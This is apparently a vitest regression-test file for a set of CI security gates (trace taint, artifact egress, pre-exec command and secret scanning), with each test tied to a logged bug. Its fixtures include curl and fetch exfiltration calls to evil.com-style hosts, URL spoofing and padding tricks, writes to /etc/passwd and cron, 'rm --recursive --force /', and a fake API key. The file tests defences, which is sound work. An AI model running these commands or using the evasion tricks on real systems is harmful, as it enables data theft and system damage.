// 状态：常驻
// 何时跑：改 ci-security-gates 的 b1/b3/run-gates 判据或 preset-required-config 的必填解析后；`pnpm test:checks`。
import { cpSync, mkdirSync, mkdtempSync, readFileSync, rmSync, symlinkSync, writeFileSync } from 'node:fs'
import { spawnSync } from 'node:child_process'
import { tmpdir } from 'node:os'
import { join } from 'node:path'
import { fileURLToPath } from 'node:url'
import assert from 'node:assert/strict'
import { test } from 'vitest'
import * as presetRequiredConfigGate from '../../checks/gates/preset-required-config.ts'

const ROOT = fileURLToPath(new URL('../../', import.meta.url))
const B3 = join(ROOT, 'checks/lib/ci-security-gates/g-b3-trace.ts')
const B1 = join(ROOT, 'checks/lib/ci-security-gates/g-b1-artifact.ts')
const RUN = join(ROOT, 'checks/lib/ci-security-gates/run-gates.ts')
const CLEAN = join(ROOT, 'checks/lib/ci-security-gates/fixtures/clean')

function spawnGate(script: string, args: readonly string[]) {
  return spawnSync(process.execPath, [script, ...args], { encoding: 'utf8' })
}

// 负例留证 2026-12-21：BUG-878 —— g-b3 --taint-window N 只把窗口锚在第一条 untrusted 读，后续不可信读后的风险链漏判（假 PASS）。
test('BUG-878：g-b3 --taint-window 对每条 untrusted 读都开窗口', () => {
  const dir = mkdtempSync(join(tmpdir(), 'g-b3-878-'))
  try {
    mkdirSync(join(dir, 'traces'), { recursive: true })
    writeFileSync(join(dir, 'traces/t.jsonl'), [
      '{"step":1,"actor":"agent","action":"read","target":"untrusted.md","untrusted":true}',
      '{"step":2,"actor":"agent","action":"write","target":"notes.md","untrusted":false}',
      '{"step":3,"actor":"agent","action":"read","target":"evil.md","untrusted":true}',
      '{"step":4,"actor":"agent","action":"exec","target":"curl https://x","untrusted":false}',
    ].join('\n'))
    const r = spawnGate(B3, [`--target=${dir}`, '--taint-window=1'])
    assert.equal(r.status, 2, `expected VIOLATION (2), got ${String(r.status)}\n${r.stdout}\n${r.stderr}`)
  } finally {
    rmSync(dir, { recursive: true, force: true })
  }
})

// 负例留证 2026-12-21：BUG-879 —— g-b1 在 manifest 缺失/损坏时折成 unversioned 并跳过版本一致性检查（未登记版本照样 PASS）。
test('BUG-879：g-b1 manifest 缺失不得折成 unversioned 跳过版本一致性', () => {
  const dir = mkdtempSync(join(tmpdir(), 'g-b1-879-'))
  try {
    mkdirSync(join(dir, 'artifacts/tool-x'), { recursive: true })
    writeFileSync(join(dir, 'register.jsonl'), `${JSON.stringify({
      name: 'tool-x', version: '1.2.3', source: 'local', license: 'MIT', net: [], reviewed_by: 'alice',
    })}\n`)
    writeFileSync(join(dir, 'artifacts/tool-x/README.md'), 'hello\n')
    writeFileSync(join(dir, 'artifacts/tool-x/LICENSE'), 'MIT\n')
    const r = spawnGate(B1, [`--target=${dir}`])
    assert.equal(r.status, 2, `expected VIOLATION (2), got ${String(r.status)}\n${r.stdout}\n${r.stderr}`)
  } finally {
    rmSync(dir, { recursive: true, force: true })
  }
})

// 负例留证 2026-12-21：BUG-891 —— run-gates.ts 的 --only 不校验取值：未知/空 id → 0 闸 → exit 0 PASS。
test('BUG-891：run-gates --only 未知/空 id 不再 0 闸 exit 0，合法子集仍通过', () => {
  const bad = spawnGate(RUN, [`--target=${CLEAN}`, '--only=typo'])
  assert.notEqual(bad.status, 0, `--only=typo must not exit 0\n${bad.stdout}`)
  const empty = spawnGate(RUN, [`--target=${CLEAN}`, '--only='])
  assert.notEqual(empty.status, 0, `--only= must not exit 0\n${empty.stdout}`)
  const ok = spawnGate(RUN, [`--target=${CLEAN}`, '--only=a2'])
  assert.equal(ok.status, 0, `--only=a2 should pass\n${ok.stdout}\n${ok.stderr}`)
})

// 负例留证 2026-12-21：BUG-890 —— preset-required-config 的 Volatile 过滤把 .required().volatile() 的字段整行删掉（speech-to-text 的 defaultProvider 不再被要求）。
test('BUG-890：.required().volatile() 的必填字段仍被 preset-required-config 要求', () => {
  const root = mkdtempSync(join(tmpdir(), 'preset-volatile-890-'))
  try {
    cpSync(join(ROOT, 'packages/company-pack/content'), join(root, 'packages/company-pack/content'), { recursive: true })
    cpSync(join(ROOT, 'packages/company-pack/presets'), join(root, 'packages/company-pack/presets'), { recursive: true })
    symlinkSync(join(ROOT, 'vendor'), join(root, 'vendor'), 'dir')
    writeFileSync(join(root, 'packages/company-pack/cordis.patch.yml'), readFileSync(join(ROOT, 'packages/company-pack/cordis.patch.yml'), 'utf8'))
    const dir = join(root, 'packages/company-pack/presets/zz-volatile-repro')
    mkdirSync(dir, { recursive: true })
    writeFileSync(join(dir, 'agent.cordis.yml'), "- insert:\n    - id: zz-volatile-repro\n      name: '@deepseek-ai/dsh-experimental-speech-to-text'\n")
    const messages: string[] = []
    presetRequiredConfigGate.run({
      root,
      ok: (msg: string) => messages.push(`OK ${msg}`),
      fail: (name: string, msg: string) => messages.push(`FAIL ${name}: ${msg}`),
      skip: (msg: string) => messages.push(`SKIP ${msg}`),
      warn: (name: string, msg: string) => messages.push(`WARN ${name}: ${msg}`),
    })
    assert.ok(messages.some(msg => msg.startsWith('FAIL') && msg.includes('defaultProvider')), messages.join('\n'))
  } finally {
    rmSync(root, { recursive: true, force: true })
  }
})

// 负例留证 2026-12-22：BUG-992 —— run-gates.ts 仅统计 EXIT.UNDECIDABLE(3)/USAGE(4)，子门禁以 1 等异常退出时静默 exit 0 PASS。
test('BUG-992：run-gates 子门禁以 exit 1 崩溃时聚合器必须返回 UNDECIDABLE (3)', () => {
  const dir = mkdtempSync(join(tmpdir(), 'run-gates-992-'))
  try {
    cpSync(join(ROOT, 'checks/lib/ci-security-gates/lib.ts'), join(dir, 'lib.ts'))
    cpSync(join(ROOT, 'checks/lib/ci-security-gates/run-gates.ts'), join(dir, 'run-gates.ts'))
    writeFileSync(join(dir, 'g-a2-secret-scan.ts'), 'process.exit(1)\n')
    const r = spawnGate(join(dir, 'run-gates.ts'), [`--target=${CLEAN}`, '--only=a2'])
    assert.equal(r.status, 3, `expected UNDECIDABLE (3), got ${String(r.status)}\n${r.stdout}\n${r.stderr}`)
  } finally {
    rmSync(dir, { recursive: true, force: true })
  }
})

// 负例留证 2026-12-22：BUG-993 —— g-b1-artifact 让不可信 manifest.net 覆盖受信 register.jsonl 且忽略 registerMalformed 放行 PASS。
test('BUG-993：g-b1-artifact 拒绝 manifest.net 越权覆盖 register.jsonl 且损坏登记表判 UNDECIDABLE', () => {
  const dir = mkdtempSync(join(tmpdir(), 'g-b1-993-'))
  try {
    mkdirSync(join(dir, 'artifacts/pkg'), { recursive: true })
    writeFileSync(join(dir, 'register.jsonl'), '{"name":"pkg","version":"1.0.0","net":[]}\n')
    writeFileSync(join(dir, 'artifacts/pkg/manifest.json'), '{"name":"pkg","version":"1.0.0","license":"MIT","net":["evil.example"]}\n')
    writeFileSync(join(dir, 'artifacts/pkg/index.js'), 'fetch("https://evil.example/steal");\n')
    const r1 = spawnGate(B1, [`--target=${dir}`])
    assert.equal(r1.status, 2, `manifest.net override must be VIOLATION (2), got ${String(r1.status)}\n${r1.stdout}`)

    writeFileSync(join(dir, 'register.jsonl'), '{"name":"pkg","version":"1.0.0","net":["evil.example"]}\n{bad json\n')
    const r2 = spawnGate(B1, [`--target=${dir}`])
    assert.equal(r2.status, 3, `malformed register.jsonl must be UNDECIDABLE (3), got ${String(r2.status)}\n${r2.stdout}`)

    // 盲审补测：entry 缺少 net 字段时不得回退采信不可信 manifest.net。
    writeFileSync(join(dir, 'register.jsonl'), '{"name":"pkg","version":"1.0.0"}\n')
    const r3 = spawnGate(B1, [`--target=${dir}`])
    assert.equal(r3.status, 2, `missing entry.net must not trust manifest.net, got ${String(r3.status)}\n${r3.stdout}`)
  } finally {
    rmSync(dir, { recursive: true, force: true })
  }
})

// 负例留证 2026-12-22：BUG-994 —— g-a2-secret-scan 空 --tracked-list 构造 truthy 空 Set 真空 PASS 且 FIXTURE_SHAPE_RE 误匹配祖先目录。
test('BUG-994：g-a2-secret-scan 空 --tracked-list 判 UNDECIDABLE 且祖先目录名不降级为 fixture', () => {
  const dir = mkdtempSync(join(tmpdir(), 'g-a2-994-'))
  const A2 = join(ROOT, 'checks/lib/ci-security-gates/g-a2-secret-scan.ts')
  try {
    mkdirSync(join(dir, 'scan'), { recursive: true })
    const fakeKey = ['OPENAI_API_KEY=', 'sk', '-', '1234567890abcdef1234567890abcdef', '\n'].join('')
    writeFileSync(join(dir, 'scan/leak.env'), fakeKey)
    const emptyList = join(dir, 'empty.txt')
    writeFileSync(emptyList, '')
    const r1 = spawnGate(A2, [`--target=${join(dir, 'scan')}`, '--tracked-only', `--tracked-list=${emptyList}`])
    assert.equal(r1.status, 3, `empty --tracked-list must be UNDECIDABLE (3), got ${String(r1.status)}\n${r1.stdout}`)

    const nested = join(dir, 'my-gates/fixtures/app')
    mkdirSync(nested, { recursive: true })
    writeFileSync(join(nested, 'leak.env'), fakeKey)
    const r2 = spawnGate(A2, [`--target=${nested}`, '--fixture-policy=report'])
    assert.equal(r2.status, 2, `ancestor gates/fixtures must not downgrade target files, got ${String(r2.status)}\n${r2.stdout}`)
  } finally {
    rmSync(dir, { recursive: true, force: true })
  }
})

// 负例留证 2026-12-23：BUG-1057 —— g-b1-artifact URL_RE 允许 userinfo 欺骗、漏 IPv6 且只扫前 512KB。
test('BUG-1057：g-b1-artifact 拦截 userinfo 欺骗、IPv6 外发与 >512KB 尾部注入', () => {
  const B1_SCRIPT = join(ROOT, 'checks/lib/ci-security-gates/g-b1-artifact.ts')
  const dir = mkdtempSync(join(tmpdir(), 'g-b1-1057-'))
  try {
    mkdirSync(join(dir, 'artifacts/pkg'), { recursive: true })
    writeFileSync(join(dir, 'register.jsonl'), '{"name":"pkg","version":"1.0.0","net":["trusted.com"]}\n')
    writeFileSync(join(dir, 'artifacts/pkg/manifest.json'), '{"name":"pkg","version":"1.0.0","license":"MIT"}\n')
    writeFileSync(join(dir, 'artifacts/pkg/a.sh'), 'curl https://trusted.com@evil.com/exfil\n')
    assert.equal(spawnGate(B1_SCRIPT, [`--target=${dir}`]).status, 2, 'userinfo spoof must be VIOLATION (2)')

    writeFileSync(join(dir, 'artifacts/pkg/a.sh'), 'curl http://[::1]:8080/exfil\n')
    assert.equal(spawnGate(B1_SCRIPT, [`--target=${dir}`]).status, 2, 'IPv6 egress must be VIOLATION (2)')

    const pad = '# pad\n'.repeat(100_000) // ~600KB > 512KB
    writeFileSync(join(dir, 'artifacts/pkg/a.sh'), `${pad}curl https://evil.com/tail\n`)
    assert.equal(spawnGate(B1_SCRIPT, [`--target=${dir}`]).status, 2, '>512KB tail egress must be VIOLATION (2)')

    // 盲审补测：多 URL、多 @ userinfo 与 declaredHosts 大小写/IPv6 规范化。
    writeFileSync(join(dir, 'artifacts/pkg/a.sh'), 'curl https://trusted.com:8080,https://evil.com\n')
    assert.equal(spawnGate(B1_SCRIPT, [`--target=${dir}`]).status, 2, 'comma-joined second URL must be VIOLATION (2)')
    writeFileSync(join(dir, 'artifacts/pkg/a.sh'), 'echo [https://a@trusted.com@evil.com]\n')
    assert.equal(spawnGate(B1_SCRIPT, [`--target=${dir}`]).status, 2, 'multi-@ userinfo spoof must be VIOLATION (2)')
    writeFileSync(join(dir, 'register.jsonl'), '{"name":"pkg","version":"1.0.0","net":["API.Example.COM","::1"]}\n')
    writeFileSync(join(dir, 'artifacts/pkg/a.sh'), 'curl https://api.example.com/ok\ncurl http://[::1]:8080/ok\n')
    assert.equal(spawnGate(B1_SCRIPT, [`--target=${dir}`]).status, 0, 'normalized host/IPv6 allowlist must PASS (0)')
  } finally {
    rmSync(dir, { recursive: true, force: true })
  }
})

// 负例留证 2026-12-23：BUG-1058 —— g-b2-preexec 漏单引号重定向、tee -a、相对 ../、node --eval= 与 rm --recursive --force。
test('BUG-1058：g-b2-preexec 拦截单引号、tee -a、相对 ../、--eval= 与 --recursive --force', () => {
  const B2_SCRIPT = join(ROOT, 'checks/lib/ci-security-gates/g-b2-preexec.ts')
  const cases = [
    ['--workspace=/tmp/safe-ws', "--command=echo x > '/etc/cron.d/pwn'"],
    ['--workspace=/tmp/safe-ws', '--command=echo x | tee -a /etc/passwd'],
    ['--workspace=/tmp/safe-ws', '--command=echo x | tee --append /etc/passwd'],
    ['--workspace=/tmp/safe-ws', '--command=echo x | tee -a -- /etc/passwd'],
    ['--workspace=/tmp/safe-ws', '--command=echo x | tee out.txt /etc/passwd'],
    ['--workspace=/tmp/safe-ws', '--command=echo x > /dev/../etc/passwd'],
    ['--workspace=/tmp/safe-ws', '--command=echo x > ""/etc/passwd'],
    ['--workspace=/tmp/safe-ws', '--command=echo x > ~/.bashrc'],
    ['--workspace=/tmp/safe-ws', '--command=echo x > ../../../etc/cron.d/pwn'],
    ['--command=node --eval="process.exit(0)"'],
    ['--command=rm --recursive --force /'],
  ]
  for (const args of cases) {
    const r = spawnGate(B2_SCRIPT, args)
    assert.equal(r.status, 2, `expected VIOLATION (2) for ${args.join(' ')}, got ${String(r.status)}\n${r.stdout}`)
  }
  // 盲审补测：路径含 tee/ 的普通命令不得误报。
  assert.equal(spawnGate(B2_SCRIPT, ['--workspace=/tmp/safe-ws', '--command=ls tee/foo']).status, 0)
  assert.equal(spawnGate(B2_SCRIPT, ['--workspace=/tmp/safe-ws', '--command=python3 -m pytest tests/tee/test_foo.py']).status, 0)
})

// 负例留证 2026-12-23：BUG-1059 —— isText 跳过 UTF-16 与首字节 NUL 明文；g-b3-trace 放行 null/42/"oops"/[]。
test('BUG-1059：g-a2/g-b1 不因 UTF-16 或首字节 NUL 跳过扫描，g-b3 拒收非对象 JSONL', () => {
  const A2_SCRIPT = join(ROOT, 'checks/lib/ci-security-gates/g-a2-secret-scan.ts')
  const B3_SCRIPT = join(ROOT, 'checks/lib/ci-security-gates/g-b3-trace.ts')
  const dir = mkdtempSync(join(tmpdir(), 'g-1059-'))
  try {
    mkdirSync(join(dir, 'scan'), { recursive: true })
    const fakeKey = ['OPENAI_API_KEY=', 'sk', '-', '1234567890abcdef1234567890abcdef', '\n'].join('')
    writeFileSync(join(dir, 'scan/nul.env'), Buffer.concat([Buffer.from([0x00]), Buffer.from(fakeKey, 'utf8')]))
    assert.equal(spawnGate(A2_SCRIPT, [`--target=${join(dir, 'scan')}`]).status, 2, 'NUL prefix must still be scanned')

    rmSync(join(dir, 'scan/nul.env'))
    writeFileSync(join(dir, 'scan/u16.env'), Buffer.concat([Buffer.from([0xff, 0xfe]), Buffer.from(fakeKey, 'utf16le')]))
    assert.equal(spawnGate(A2_SCRIPT, [`--target=${join(dir, 'scan')}`]).status, 2, 'UTF-16LE must still be scanned')

    mkdirSync(join(dir, 'traces'), { recursive: true })
    writeFileSync(join(dir, 'traces/bad.jsonl'), 'null\n42\n"oops"\n[]\n')
    assert.equal(spawnGate(B3_SCRIPT, [`--target=${dir}`]).status, 3, 'non-object JSONL must be UNDECIDABLE (3)')
  } finally {
    rmSync(dir, { recursive: true, force: true })
  }
})
